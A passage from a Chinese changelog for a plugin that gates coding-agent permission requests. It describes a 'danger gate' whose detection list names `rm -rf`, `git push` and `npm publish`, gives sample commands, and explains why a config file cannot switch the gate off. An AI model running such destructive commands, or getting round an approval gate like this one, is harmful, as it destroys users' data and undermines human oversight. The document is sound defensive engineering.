| `14:49:17` | 日志逐字 `process.exiting exit_code=143 reason="signal_term"` = 本插件空闲回收（`lib/index.js` 的 `scheduleDispose` → `bridge.dispose()` + `bindings.delete(childId)`） |
| 15:18:49（进程 #2，`SessionStart:resume`） | 走**冷恢复** `bridge.reconnect()` 重建记录 |
| 15:19:41 / 15:21:52 | 询问耗时变成 **87241 ms（人工点球）** / 挂起 |

离线复刻（同一真实帧、只换 binding 记录）：热记录 ⇒ `tier:disk` 自动放行、`readUserAllowlist()` 调 1 次；
冷记录 ⇒ 弹 pending、`readUserAllowlist()` 调 **0 次**，且 emit 载荷与现场那条挂起请求**逐字段一致**。

### Fixed

- **`lib/tools/product-submit.js`（根因）**：冷恢复分支重建记录时补齐 `cwd` 与 `parentSessionId`
  （取值优先级：**registry 持久值 > 会话头 `agent.session.header` > 本次恢复用的 cwd**）。
  判据侧 `lib/index.js` 的两道作用域守卫（`if (!danger && bindParentSessionId)` / `if (!danger && bindCwd)`）
  原本因字段为 `null` 而整体不成立 ⇒ `ruleSources = []` ⇒ `evaluateRuleSources([]) = {allowed:false}` ⇒
  每条 ACP 权限请求都转人工。补齐后落盘档 / 工作区域档 / 会话档恢复正常求值。
- **`lib/index.js` `persistRemote`**：把 `parentSessionId` 一起落 registry（原先只落 `{product, remoteId, cwd}`），
  使「本会话允许」这类**会话档**能跨空闲回收与进程重启存活。
- **`lib/index.js`（加固，非放开）**：绑定反查时记录缺字段则回退 `registry.get(childId)` —— 回退值与绑定值同源
  （同一 child 的持久条目），不改变 cwd 作用域，只是防止同类"静默失效"再次发生。
- **副作用**：`appendUserRule` 要求非空 `cwd`（`lib/user-allowlist.js`）；冷恢复丢 `cwd` 时用户点
  「总是允许（项目内）」**也写不进盘**。本版一并修复。

### Tests

- 新增 `test/permission-cold-recovery.test.js`（7 用例）：记录必含 `cwd`/`parentSessionId`（含回退链两例）、
  `persistRemote` 必落 `parentSessionId`、冷恢复记录 + 执行类帧 + 命中落盘规则 ⇒ **`allow`、不发
  `permission-pending`、`readUserAllowlist()` 被调用**、**反向钉子**（记录无 `cwd` 且 registry 无值时仍须询问，
  且**不得**读落盘白名单 —— 禁止用"无条件读盘"绕过 cwd 作用域）、回退命中、`cwd` 空时拒绝写盘。
- `test/permission-handler-wiring.test.js` 同步新增自由变量 `registry` 注入（默认 `{get:()=>undefined}`，既有用例行为不变）。
- 读数：改前 `# tests 587 / # pass 587 / # fail 0`、`lint ok: 57 files`；改后 **`# tests 594 / # pass 594 / # fail 0`**、**`lint ok: 58 files`**。
  先红后绿：最终测试文件跑在未改 lib 上 ⇒ `7 tests / 2 pass / 5 fail`。
  变异：还原记录字段 ⇒ 3 红；去掉 `bindCwd` 守卫 ⇒ 反向钉子 T4 红；去掉 registry 回退 ⇒ 红；`persistRemote` 不落 `parentSessionId` ⇒ 红。

### 已知边界（仍会询问，属设计）

请求路径不被任何规则覆盖；危险门命中；`reqPaths` 为空的无路径请求（如联网搜索）。
另：**本补丁前已存在**的 registry 老条目没有 `parentSessionId`，其「本会话允许」跨回收是否恢复取决于运行时会话头是否可读
（`cwd` 在老条目里已有 ⇒ 落盘档 / 工作区域档不受影响）。

## [0.7.16] — 2026-10-07

**纯加法：危险门命中的 ASK 在 `permission-pending` 载荷里带上「为什么问」的归因与命令正文。**
判定入口、判定顺序、5 条命令名单、全文危险词层、`allow-once` 的语义**一字未动**。

> 用户原话：「碰到是高危情况下 的悬浮球弹出，只需要提示 **高危操作权限申请**，这种情况下，
> 按钮操作 只需要提供 **允许一次** 和 **拒绝**。」追加硬要求：「需要保留**相关命令的操作内容**」。
> 兄弟仓 `dsh-agent-dispatch` 同批发 **1.12.15**，据此渲染专用弹框。

### Added —— 归因透出（只加字段，不参与任何判定）

| 字段 | 出现条件 | 内容 |
|---|---|---|
| `askReason` | **仅**危险门命中的 ASK | 固定 `'danger'`（其它原因的 ASK 载荷一字不变，连键都不加） |
| `dangerRule` | 同上 | 命中规则名（`rm -rf` / `git push` / `npm publish` / `text:*` / `command-too-long` …） |
| `dangerSegment` | 同上 | **命中的那段片段原文**（不 trim、不折叠空白） |
| `dangerCommand` | 同上 | 命令正文原文，截 `MAX_DANGER_COMMAND_CHARS = 20000` |
| `dangerCommandOmitted` | 同上 | 被省略的字符数（**如实报数**，不静默截断） |

- `lib/dangerous-commands.js:1416-1429`：`dangerousExecuteMatch` 的命中结果加 `command` / `commandOmitted`
  两个展示字段；`rule` / `segment` / `source` 取值不变，任何判据都不读这两个新键。
- `lib/dangerous-commands.js:519`：新增 `MAX_DANGER_COMMAND_CHARS = 20000`（**展示**上限，与判定用的
  `MAX_DANGER_TEXT_CHARS = 256KB` 无关）。为什么要上限：pending 载荷要经事件与 REST 两道转发，
  几 MB 正文整块塞进授权弹框的 DOM 会把面板冻住。
- `lib/index.js:461-467`：`permission-pending` emit 里 `...(danger ? {…} : {})`。`danger` 的取值与位置
  都没动 ⇒ **危险 ASK 必带归因、非危险 ASK 一个键都不多**（两条都有用例钉）。

### 现场缺陷（本版解决的）

旧渲染只给 `description` 的前 160 字符 ⇒ 命中片段落在命令尾部时，用户在球上看不到 `rm -rf`，
把高危请求当普通请求点了允许；同时黄球照样给出「本会话总是允许该工具 / 总是允许(项目)」并写着
「（本会话将记住：qoder:bash）」——那是**错误承诺**（危险门与档位无关，写了下次照样问）。

### Tests

- `npm test`：**587 / 587**（577 → 587）；`npm run lint`：**lint ok: 57 files**。
- 新增 `test/dangerous-commands.test.js:94-133` 5 条（命中信息带正文、省略数如实、上限 20000、
  正文来源四路径不丢判定）与 `test/permission-handler-wiring.test.js:3084-3172` 5 条
  （危险 ASK 带归因 / 非危险 ASK 不带 / **尾部命中**用例 / 判定零变更对照 / 上游缺正文时的如实降级）。
- 反退化：K 组 6/6、M 组 14/14；判定差分语料 **变松 0 / 变严 0 / 归因漂移 0**（与 0.7.15 冻结树逐条对照：
  40,000 条文本 × `dangerousCommandMatch` + 40,000 × 4 种正文来源 = 160,000 帧 × `dangerousExecuteMatch`，
  比对的是 `{hit, rule, segment}` 与 `{hit, rule, segment, source}`——新字段 `command / commandOmitted`
  不参与判定，命中项里 28,298 帧带上了正文）。
- 变异自证：把 emit 的归因展开改成 `...({})` ⇒ `test/permission-handler-wiring.test.js` **108/112（4 红）**。

### 跨仓

载荷是**加法字段**：旧版 `dsh-agent-dispatch` 忽略未知键 ⇒ 滚动升级不炸。兄弟仓在拿不到归因时
**保持原渲染**（用户裁定：不在渲染层复制一份危险判定做兜底），所以黄球那一半需要两仓一起上。

## [0.7.15] — 2026-10-06

**判定模式变更（用户裁定）：在原有「按段 / 形状」判定之上，再加一层**全文危险词判定**，
并把危险字样做成**可配置项**。方向只加不减：本版不含任何放宽。**

> 用户原话：「改成全文子串判定：文本里出现危险字样就弹」；「做成一个配置项，以后可以动态增加
> 高危判断的字符串。目前预设 `rm -rf`、`git push`、`npm publish` 三个先」。
> 上一版里那句「句中只是提到 ⇒ 不弹」的口径**已被本裁定取代**（0.7.14 段落已就地标注）。

### Changed —— 模式变更与代价（用户裁定）

- **新增 `scanDangerPatterns`，作为 `matchText` 的最后一遍**（前面的按段判定、形状判据、
  双读/三读**全部保留**，任一遍命中即返回）。两个入口都覆盖：`dangerousCommandMatch`（命令文本）
  与 `dangerousExecuteMatch`（帧路径；正文来源仍是 `rawInput.command` / `arguments.command` /
  `content[].content.text` / `title` 四条）。
- **配置项**（用户裁定「以后可以动态增加」）：`$DSH_HOME/data/dsh-danger-patterns.json`
  （`$DSH_HOME` 缺省 `~/.dsh`），schema `{ "patterns": ["deploy --force"] }`（`_readme` 注释字段可带）。
  **配置只增不减**：内置三项 `rm -rf` / `git push` / `npm publish` **恒生效，配置文件无法关闭**。

  | 情形 | 行为 |
  |---|---|
  | 文件缺失 | 等价于"没有追加项"（内置三串照常生效，正常状态，不告警） |
  | JSON 坏 / `patterns` 不是数组 | 同样等价于"没有追加项" + **按摘要各告警一次**（绝不因读取失败变成"不判"） |
  | `patterns: []` | 等价于"没有追加项"（**不是**关闭开关），不额外告警 |
  | 追加项 | 逐条 `trim` / 丢空串 / 去重 / 与内置三串去重；命中归因 `text:custom:<原串>` |
  | 匹配方式 | **字面字符串**（容忍空白与包裹引号），**不执行正则**（配置串不会被当模式编译） |
  | 大小写 | **不敏感**：配置串与文本两侧都按小写比对（与 `dsh-agent-dispatch` 的 `i` 标志同构）；归因串保留配置里的**原串**大小写 |
  | 免重启 | 按 `(mtimeMs, size)` 变更重读；未变化不读盘。**新增/删除追加项立刻生效**，内置三串始终在场。**边界**：同毫秒 + 同尺寸的原地改写不会被识别为变更（这一次仍用旧表，改长度或加一个空格即触发重读） |
  | 方向 | **配置只会让门更严**（最多是更爱弹一次），**不可能放松** |

  **为什么不可关闭**：`~/.dsh/data/` 是**可写**目录 —— 若允许用配置关掉这层判定，任何一条命令
  只要写个 `{"patterns":[]}` 就能把自己的危险门**解除武装**，与用户「只加不减、更保守」直接冲突。
  代码层同时钉死：`readDangerPatterns()` 返回值**永不为空**，`scanDangerPatterns()` 收到空表/非法值
  也回到内置三串 ⇒ **不存在"关闭"这个状态**（用例 J7/J8/J9 与 wiring 配置 E2E 逐条钉住）。
- **匹配语义**：容忍空白（`rm  -rf`、`rm<TAB>-rf`）与包裹引号（`rm "-rf"`），**大小写不敏感**
  （`RM -RF`、`GIT PUSH`、`Git Push` 照旧命中；比对用小写副本，留痕片段仍是原文）；词间必须有空白；
  首尾有**词边界** ⇒ `perform -rf`、`legit push`、`digit push`、`npm publisher`、`git pushd`、
  `git pushpin`、`yarn publishing`、`rmdir -rf`、`format -rf` 都不算。
- **归因**：内置三串记 `text:<串>`（`text:rm -rf` / `text:git push` / `text:npm publish`），
  追加串记 `text:custom:<原串>`；既有规则 id（`rm -rf` / `npm publish` / `pnpm publish` /
  `yarn publish` / `git push` / `shell-nesting` / `wrapper-nesting`）**一律不变**。
- **代价（如实登记，用户裁定接受，不是缺陷）**：**文本里出现危险字样就弹**，包括只是"提到"——
  提交正文 / 文档写入 / `echo` 引述 / `grep` 模式 / 注释五类都会多弹一次：
  `git commit -m "fix: avoid rm -rf"`、`git log --grep "git push"`、`grep -rn "npm publish" docs/`、
  `echo "git push"`、`# 注释：不要用 rm -rf`（用例钉在纯函数 J 组与 wiring「提及代价」E2E 里）。
- **结构/计数判据保持不变**：`shell-nesting`（第 3 层 shell）/ `wrapper-nesting`（第 9 跳包装）是
  **计数**判据，全文子串表达不了"嵌套几层" —— 若用子串**替换**它们，会直接丢掉 612 条命中（终审实测）。
- **「只做加法」的两条证据**（配置文件无法移除内置三串 ⇒ 不再用"关掉新层后逐条相同"作证）：
  1. **逐行结构 diff**：与 0.7.14 冻结树相比，`lib/dangerous-commands.js` 的改动只有
     ①新增本节的常量/配置读取/匹配与扫描函数（+ 其注释）；②`matchText` 末行多一次
     `scanDangerPatterns(normalized)` 兜底（并把第 ③ 遍改为"命中才返回、未命中继续往下"）；
     ③文件头文档与「不覆盖」清单改写。**按段判定、规则表、形状判据、归一化的代码逐行未动**。
  2. **变异反证（M-J1 / MDX）**：删掉 `matchText` 末行的全文扫描（`return scanDangerPatterns(normalized)`
     → `return null`）⇒ **纯函数文件 69/101（32 红）**、**wiring 105/107**，而 **K1/K2/K3/K3b 四张
     反退化回归表全绿**（K3b 的 7 条 0.7.14 旧帧在变异体上 7/7 通过）；**转红的是新增面**：
     **K3c（新增面走帧入口）与 K4（新增面五位置）**，外加 J 组新增面与"按裁定翻成 HIT 的旧口径用例"
     —— 证明"删掉新层只会变回 0.7.14，不会动既有命中"。
     **口径更正（终审 Major-2）**：此前这里写的是"60/81（21 红）"，那是**旧用例结构**下的轮中读数；
     且当时**新增面断言塞在 K3b 体内**，变异后 K3b 会因 `null.rule` 抛 `TypeError` 整体转红，
     使"K3b 全绿"在测试粒度上不成立 —— 已按终审 Minor-6 把该断言拆成独立用例 **K3c**
     （`test/dangerous-commands.test.js`，K3b 现在只含 0.7.14 旧帧），上表的分组读数就是拆完后的实测。
- 默认配置下对 0.7.14 的 **406,130 条**语料差分：**变松 0**、变严 52,707、判定相同 349,193；
  另有 4,929 条**归因变化**（判定都在拦，只是先命中的规则名换成了 `text:*`）。
  对 0.7.10 的 4,292 条语料差分：**变松 0**、变严 169、归因变化 1,062。
  **作用域（读这两个数必须带上）**：都是**默认配置**下的读数（语料把命令写在自身文本里，配置层不参与）；
  **不覆盖**「用户配置的追加条目数落在 1025–4096」这条带 —— 相对上一版（上限 4096），那一段确有放行方向
  变化，逐条登记在下方「跨仓统一（0.7.15 ↔ 1.12.13）」一节。
- **反退化回归表（常驻用例 K 组，用户重申的不变量「只会更保守严格，而不应该退化」）**：
  ① 结构判据归因逐条不变（10 条）；② `rm` 双标志等价写法（15 条）；③ 0.7.14 冻结树实测命中的
  **59 条**代表输入 —— 判定与归因 id 逐条不变；④ 新增面五种位置（命令头/段中/引号内/归一化拼接后/
  配置自定义串）必须 HIT。
- **性能（如实登记；终审 Minor-6 + 文本上限后的口径）**：
  · **它只在"前面各遍全都没命中"时才跑**，**且只在文本 ≤ `MAX_DANGER_TEXT_CHARS`（256KB）时**才跑
    —— 超长直接判 `command-too-long` 返回（不扫）。`sudo×100k + ls` 这类命中 `wrapper-nesting`
    的输入根本到不了它。
  · 执行时成本**线性**（无 O(n²)）：良性文本 64KB **0.103ms**、128KB **0.159ms**、256KB **0.249ms**
    （大小写折叠走原生 `toLowerCase()` 快路径；只有极罕见的"折叠后长度变化"才退回逐码点、保长折叠）。
  · **每次判定的固定成本是 `readDangerPatterns()` 的 `statSync`**（缓存命中也免不掉）：20k 条小命令
    53ms → 577ms（≈29µs/次）；配置读取本身另有四道防线上界（见"复核修复"一节）。
- 版本 `0.7.14` → `0.7.15`（`package-lock.json` 的 `version` 字段同步，依赖树零变化）。

### Fixed（终审 Minor）

- `normalizeCommandText` 注释里那处**事实错误**的例子（原写 `echo hi` ⏎ `- rm -rf /tmp/x` 是
  "HIT 变 MISS"，实测 0.7.10/0.7.13/0.7.14 三版都 MISS）换成实测过的 `echo hi` ⏎ `rm -rf /tmp/x`，
  并注明：v0.7.15 的全文层会另外兜住它，但换行折空格丢的是**段首语义**，不能拿新层给旧口径背书。
- `unquoteToken`（落单/重复引号归一）造成的**单向宽松**补正面断言承认代价（J10：
  `git push"` / `npm publish"` / `git ""push""` 命中）。
- 续行扫描比真 shell 宽（`rm \ ` ⏎ `-rf` 检测层会弹、而 shell 因 `\ ` 是转义空格并不执行）在注释
  里写明，避免被读成"与 shell 等价"。
- **文档口径统一（终审 Minor-1）**：文件头与配置节里"配置项可随时加减 / 空数组就会关掉这层"的
  旧说法全部改成权威口径 —— `patterns` 是**追加**；`[]` / 坏 JSON / 非数组 = 没有追加项，
  **内置三串恒生效**。验收（旧措辞须 0 命中）：`grep -rn '<旧措辞>' lib/*.js CHANGELOG.md README.md`。
- **全文层改为大小写不敏感（终审 Minor-2，对齐 A 仓的 `i` 标志）**：改前 `echo "GIT PUSH"`、
  `echo "RM -RF /tmp/x"`、配置 `DEPLOY --FORCE` 对 `deploy --force` 全是 `null`，而文件头却自称
  "不敏感"（口径与实现相悖）。现在配置串与文本**两侧都折叠后比对**（方向只会更严）；
  `text:custom:` 归因仍保留配置里的**原串**大小写（用例 J12）。
- **非法表的守卫补直测（终审 Minor-3）**：`scanDangerPatterns('x', [null] / [123] / [{}] / [''])`
  均 `null` 且**不抛**（用例 J11）；过滤掉非法/空白条目后**没有有效条目**时回退内置三串
  —— `[]` / 非法值一律等于"没有追加项"，这层**没有"关闭"状态**。
- **告警用例补牙（终审 Minor-4）**：坏 JSON 与非数组两条告警改为**按摘要各计一次**。改前只数总数，
  静默其中任一条测试仍会全绿；现在 J7 分别断言"危险词配置读取失败 = 1"与"不是数组 = 1"
  （实现侧 `warnPatternsOnce` 也随之按摘要去重，"各告警一次"这句话才字面成立）。
- **免重启的边界（终审 Minor-5，只改文档）**：`(mtimeMs, size)` 为 key ⇒ 同毫秒 + 同尺寸的原地改写
  会用旧表（终审实测 200 次里 1 次陈旧读，随后自愈；A 仓同款机制）。表里已写明该边界，
  **未改机制**（改成内容哈希会牺牲免重启语义）。
- **性能叙述不得夸大（终审 Minor-6，只改文档）**：全文层只在"前面各遍都没命中"时执行，成本线性
  （`scanDangerPatterns` 600KB 0.54ms / 2.4MB 1.91ms；对抗性 500KB 端到端 +36ms）；每次判定的
  固定成本是 `readDangerPatterns()` 的 `statSync`（20k 条小命令 53ms → 577ms，约 29µs/次）—— 不能
  把它归给"全文扫描"，也不能把整层说成"零成本"。

### 复核修复（B1 阻断 + m7/m8/m9 + 跨仓对齐）

- **B1（阻断）配置读取不再可能同步无限阻塞，且**类型判据只看 fd**（终审 m6：修掉残余 TOCTOU）**：
  `readDangerPatterns()` 现在 `openSync(file, O_RDONLY | O_NONBLOCK)` + `fstatSync(fd)`，**只认
  `st.isFile()`** —— 不是普通文件（FIFO / 字符设备 / 目录…）一律按"没有追加项"降级、告警一次
  `危险词配置不是普通文件`，**根本不读**（读 FIFO 或 `/dev/zero` 会**同步无限阻塞**，`try/catch`
  拦不住；而 `lib/index.js` 的 `dangerousExecuteMatch` 是同步调用、位于一切放行判定之前 ⇒ 会把整个
  Node 事件循环冻死）。**"先 stat 再读"不够**：终审 m6 用"`statSync` 谎报普通文件 100B、路径实为
  FIFO"复现了 `stat` → `read` 之间的类型变化（`timeout 6` ⇒ exit 124）⇒ 本版把类型判据移到 fd 上
  （`statSync` 只用来算缓存键，不参与决策）：`O_NONBLOCK` 下 FIFO 的 open 不等待写端（无写端也立刻
  成功），随后按 fd 判类型决定读不读 ⇒ **没有"先读"的窗口**；fd 在 `finally` 里 `closeSync`。
  另加**尺寸上限** `MAX_DANGER_CONFIG_BYTES`（1MB，超限不读 + 告警一次 `危险词配置过大`）与
  **有界读**（缓冲就是 fd 自报的尺寸，`readSync` 循环**绝不多读一个字节**）。
  实机读数（子进程 + 8s 超时；载荷 `echo "npm publish" && ls -la /tmp` 的执行类帧）：

  | 配置形态 | 修复前（终审实测） | 修复后（本仓实测） |
  |---|---|---|
  | 缺失 | 144ms / `text:npm publish` | 总 119ms（调用 2ms + 读表 0ms）、`text:npm publish`、静默 |
  | **FIFO** | **8s 未返回（exit 124）** | 总 125ms（3ms + 0ms）、`text:npm publish` |
  | **软链 → `/dev/zero`** | **8s 未返回** | 总 119ms（2ms + 0ms）、`text:npm publish` |
  | 软链 → `/dev/urandom` | 同族（字符设备） | ≤1s、`text:npm publish`、告警一次 |
  | 目录 | 同族 | ≤1s、`text:npm publish`、告警一次 |
  | 悬空软链 / 自指软链 | 0ms 回退 | ≤1s、`text:npm publish`、静默 |
  | **TOCTOU（`statSync` 谎报 100B、实为 FIFO）** | **8s 未返回（m6 实测 exit 124）** | ≤1s、`text:npm publish`、**`readCfg=0 / openCfg=1 / closeCfg=1`**（只统计配置 fd 上的 IO；终审 Minor-1：此前写的"`readFileSync` 零调用"对任何实现恒真，已废弃） |

  八档全部 ≤1s 且门**照旧拦**（`text:npm publish`，不是 `null`），`readDangerPatterns()` 立即回到
  内置三串。用例 M1/M2/M13/M14 常驻（构造在临时目录、测完清理；探测跑在**子进程 + 超时**里，
  回归时用例失败而不是挂死整套测试），M12 另钉"50 次真实读取后 fd 数不增长"（去 `closeSync` ⇒ 红）。
- **m7 配置条目不再走 spread（**纵深防御**；真正兜住栈溢出的是条数上限）**：
  `extra.push(...raw.patterns)` → `for…of` 逐条 push。**叙事更正（终审 m2）**：忠实变异（只把逐条 push
  换回 spread、保留告警与上限）⇒ 92/92 全绿 ⇒ 兜住栈溢出的**是 m8 的 `MAX_DANGER_PATTERNS`**
  （最大展开面 ≤ 1024 个实参 ⇒ 栈溢出不可达），逐条 push 只是纵深防御。实测（本机 Node v22.22.2）：
  **≤1MB 但 156,000 条唯一条目**（base36，配置 1,044,026 B）⇒ 走条数上限 ⇒ 表长 `3 + 1024`、30ms 级、
  无异常、告警一次"条数过多"；**同一份夹具在上一版**（无上限的 spread）上抛
  `RangeError: Maximum call stack size exceeded` —— 且被该函数自己的 `try/catch` 吞掉，观感是"整份配置
  悄悄消失、只剩内置三串"（实测 `len = 3`）。栈溢出阈值实测：120,000 条不抛 / **130,000 条起抛**
  （另测 170,000 条重复条目、680,014 B ⇒ 同样抛）。用例 M11 常驻（156,000 条 + 体积与条数前置断言；
  唯一条目若要凑到 17 万条必然 >1MB，那会走尺寸上限、测不到条数上限，故取 15.6 万）。
  **另一处口径说明**：B1 的 1MB 尺寸上限比"20 万条"更早生效 ⇒ 4.4MB / 20 万条配置返回的是
  **内置三串**（+ 一条"配置过大"告警），**不是**"3 + 200000"；实测该配置不抛异常、读取 < 2s、
  判定照旧（`echo "npm publish"` ⇒ `text:npm publish`）。
- **m8 配置规模上限**：`MAX_DANGER_PATTERNS = 1024`（超出只取前 1024 条 + 告警一次"条数过多"）、
  `MAX_DANGER_PATTERN_CHARS = 4096`（单串超长 ⇒ 跳过该条 + 告警一次）。二者都**只降级、不关层**：
  内置三串恒生效，被跳过的条目只是"不再加严"。实测 **1,025 条 ⇒ `3 + 1024` 条**（第 1025 条被跳过、
  告警一次）、**5,000 条 ⇒ 同样 `3 + 1024` 条**、**恰好 1,024 条 ⇒ `3 + 1024` 条且不告警**
  （`>` 而非 `>=`，用例 M3b 钉住）；超长单串 ⇒ 只跳过那一条，其余照常生效。
- **跨仓统一（0.7.15 ↔ `dsh-agent-dispatch` 1.12.13，用户裁定）**：`dsh-danger-patterns.json` 是**两仓
  共用**的配置文件，而两仓最初各写了不同的规模上限（A 追加条数 256 / B 4096），同一份配置在两个门上
  被认下的条数不同 ⇒ 会被当成 bug 的口径分裂。现统一为**三道上限完全一致**：文件 ≤ 1MB、
  **追加条数 ≤ 1024**、单串 ≤ 4096 字符。B 侧本版把 `MAX_DANGER_PATTERNS` 由 4096 调到 **1024**
  （降级方式不变：仍是"超出只取前 N 条 + 告警一次"、内置三串恒生效）。
  **如实登记的覆盖变化 —— 两个参照系要分开读**：
  **(a) 相对已部署基线（B 0.7.10 / A 1.12.7）：不构成回归。** 那两版的 lib 里 `grep dsh-danger-patterns`
  **皆为空**（整条"危险词配置"特性是 0.7.15 新加的，A 侧同一特性在 1.12.x 才出现）⇒ 对已部署行为而言
  这一层是**纯新增**，1024 与 4096 谁大谁小都不改变"以前根本不看这个文件"这个事实。
  **(b) 相对上一版未发布的 B（上限 4096）：确有放行方向变化，机制是"条目下标 ≥ 1024 的全部不再生效"。**
  即**配置里 `index ≥ 1024` 的追回项一律不参与判定**（`index 0…1023` 照常）—— 2,000 条配置下就是
  **976 条**不再生效。逐下标枚举实测（每条写成 `zz<i>`，命令 `echo zz<i> now`）：
  上一版（上限 4096）`index = 0/500/1022/1023/1024/1025/1500/1999` **全部 HIT**；
  本版（上限 1024）`0/500/1022/1023` **HIT**、**`1024/1025/1500/1999` 全部 `null`**；内置三串两版都命中。
  **这是 1024 对齐的已知代价**；**默认配置下对三条基线（`7ad4bedf` / `501aa0e6` / `b04d9939`）的差分仍为
  `LOOSER = 0`**，例外只此一带（"1 处"只是所测语料里的读数，机制以上面的下标口径为准）。用户加 1,000 条
  模式时两仓**都完整生效**；超过 1024 条时两仓都开始跳过、各自告警一次。对 A 仓而言这一改动是**加严**
  （256 → 1024）。
- **m9 `foldCase` 的"保持长度"兜底路径补覆盖**：`foldCase` 导出为**测试缝**，用例逐项钉住
  `foldCase(x).length === x.length`（`İ`×5 / `aİb` / `ß` / `ẞ` / `e\u0301` / `İstanbul` …），并断言
  `İ` 之后的 `GIT PUSH` / `rm -rf` 判定与 `segment` 切点**逐字对齐**。
  **更正终审的一处前提**：`ẞ`(U+1E9E) 的 `toLowerCase()` **就是** `ß`(U+00DF)、长度不变 ⇒ 二者
  **互相命中**（实测 `'ẞ'.toLowerCase() === 'ß'`），不是"永不互命"；真正的边界是 `İ`(U+0130) 这类
  **折叠会变长**的码点 —— 保留原字符 ⇒ 该位置不参与折叠（内置/常见模式不受影响，实测判定与切片均正确）。
- **跨仓对齐①文本上限（fail-closed）**：新增 `MAX_DANGER_TEXT_CHARS`（256KB）；超过 ⇒ 全文层直接返回
  `command-too-long`（**照拦**，与 A 仓 `COMMAND_TOO_LONG_RULE` 同向），**绝不**变成"太长就不扫、
  就放行"。实测 360KB 命令 ⇒ `command-too-long`（端到端 25ms；层内 0.035ms 直接返回）；
  256KB 及以内正常扫描。
- **跨仓对齐②缺失配置保持静默**：B 仓**维持现状**（ENOENT 只当"没有追加项"、不打日志；空文件/纯空白/
  缺 `patterns` 键的模板同样静默；只有坏 JSON / `patterns` 存在但非数组 / 非普通文件 / 过大 / 超限才告警）。
  A 仓侧另行对齐，本仓不改。
- **跨仓对齐③全文层执行深度：不做**（保持"每一层递归都跑"）。理由：顶层那次调用已经在**整段归一化
  文本**上扫过全文（覆盖是超集），去掉嵌套层的扫描**理论上**不会新增漏判；但"嵌套正文单独归一化后的
  文本 ≠ 顶层归一化文本的子串"这一族反例（续行拼接、字面 `\n`、引号内切段行为不同）我拿不出
  **等价证明** ⇒ 按终审规则"无法证明就保持现状"，改为在 README 写清这处跨仓差异。
- **文本上限的等值边界**：`text.length > MAX_DANGER_TEXT_CHARS` 是**严格大于** —— 恰好 262,144 字符
  仍走正常扫描（用例 M10 用"恰 256KB + ` rm -rf /tmp/x`"钉住，变异成 `>=` 即红）。
- **`scanDangerPatterns(text, <显式表>)` 的语义写进 JSDoc（终审 m8 nit）**：显式传**非空**表即
  **完全替换**（内置三串**不**并入；如 `scanDangerPatterns('rm -rf /tmp/x', ['deploy --force'])` ⇒ `null`），
  这是给用例用的**测试缝**；生产只有 `matchText` 一处调用、走缺省值（读配置）。空表 / 非法值仍回到内置三串。

### 操作事故与纪律（0.7.15 复盘，终审 Major-2 要求登记）

- **事故**：单独复现 B1 阻断（FIFO 挂死）时，我把 `/tmp/psub-r8/m7/pristine/` 这份**基线副本原地变异**，
  而随后的"恢复"命令又把变异体写回了仓库 —— 仓库里一度是变异体（少了 `isFile` 守卫）。
  已用**变异前**留存的副本逐字节恢复（`/tmp/psub-r8/m7/mut-b1a.js`，md5 `7ad4bedff77d73ee1780fc0755ae7f21`），
  并经独立核对（81/81 冻结表 md5、`diff -r`、守卫在位）确认无残留。**读数口径（终审 Major-2 更正）**：
  恢复当时记的是**轮中读数 92/92（纯函数）+ 568/568（全量）**；**本版冻结件**的实际读数是
  **101/101（纯函数）+ 107/107（wiring）+ 577/577（全量，连跑两次）** —— 两者都对，但别把轮中数字
  当成冻结数字读。**`npm run lint` 为 `lint ok: 57 files`**（本轮按终审 Minor-5 把 `scripts/` 也纳入
  `node --check`，此前 56 files 只覆盖 `lib/` + `test/`）。
- **纪律（本轮显式固化）**：**变异前必须先留存一份独立的基线副本并记录其 md5**，恢复后用 `cmp` + md5
  **逐字节**校验，再看一遍 `grep -E "MUT|XXX|DEBUG|if \(false"` 为空。同坑在 0.7.10 段已有同类教训
  （"pristine 副本被污染 ⇒ 假绿"），本版**重犯**故单独登记；0.7.10 那条约定的"改动前先冻结快照"
  在本版被落实为"变异前先冻 md5"。
- **用例删除登记（Coverage 损失）**：0.7.15 全文层上线后，原先断言"载荷里的危险字样**不参与判定** ⇒
  `null`"的三条载荷夹具（`echo "rm -rf is dangerous"`、`grep "git push" CHANGELOG.md`、
  `sed -e "s/git push/x/" notes.md`）与新语义**直接冲突**（现在三条都判 `text:*`，实测已确认）⇒
  **删除而不是翻转**。同类"提及即命中"的正向覆盖已在 E5（正文/引号/`grep` 参数）与 K4（新增面五位置）
  正面钉住 ⇒ 覆盖损失≈0；损失的是"旧口径下这三条判 null"这个已作废的前提。
- **本轮终审 Minor-1（已修）：空/模板配置静默化**。0 字节 / 纯空白 / 缺 `patterns` 键（含 `{}`、
  只有 `_readme` 的模板）/ `patterns: []` ⇒ **静默**按"没有追加项"（用户先 `touch` 个模板文件是正常用法，
  不该刷"读取失败"）；只有 `patterns` **存在但不是数组**才告警一次。用例 **M16** 钉住七种形态的
  告警条数与表长（把静默分支去掉 ⇒ 转红）。README 的降级表已补这两格。
- **本轮终审 Minor-2（已修）：把"没读"的断言改成有区分力的计数**。M1/M2/M13/M14 原先断言的
  "`readFileSync` 零调用"对任何实现恒真（源码里根本没有该调用）⇒ 改为**只统计配置 fd 上的
  `readSync` / `closeSync`**：非普通文件档必须 `readCfg === 0`、`openCfg === 1`、`closeCfg === 1`
  （Node 自己的模块加载内部也走 `fs.readSync`，故计数器按"是否配置 fd"过滤，避免把噪声算进来）。

### 下版本待办（本版登记，本轮明确不修）

- **旧 wiring harness 的 pending-promise 问题（终审 Major-3 登记）**：用 0.7.10 的旧测试文件对跑新 lib 时，
  纯函数 41 例 ⇒ 33 pass / 8 fail（皆**更严**，无放宽），而 wiring **104 例** ⇒ 52 pass / **0 fail /
  52 cancelledByParent** —— 首个失败用例抛出后 `permissionHandler()` 的 promise 永远 pending
  （审批替身是 `() => new Promise(() => {})`），于是后续用例被父级取消。**「0 fail」会掩盖一半覆盖损失**
  （好在 `# cancelled` 仍会打印）。**总数口径更正（终审 Major-3）**：旧文件数是 **104**（52 + 52 = 104），
  `git show HEAD:test/permission-handler-wiring.test.js`（md5 `6a6272646762a9bd65b0bbd49c934e86`）；
  **107 只在新文件上成立**（0.7.11–0.7.13 = 103、0.7.14 = 104、本版 = 107）。待办：①**request 替身需
  可兑现/可超时**（或 `t.after` 里 settle），验收标准＝**故意让第一条失败后 `# cancelled 0`**；
  ②补 `command-too-long` 的**常驻 wiring E2E**；
  ③1024 条模式时的**首字符索引**优化（终审实测 260µs → 预计 ~30µs/判定；**本轮不做**，理由：新层净贡献
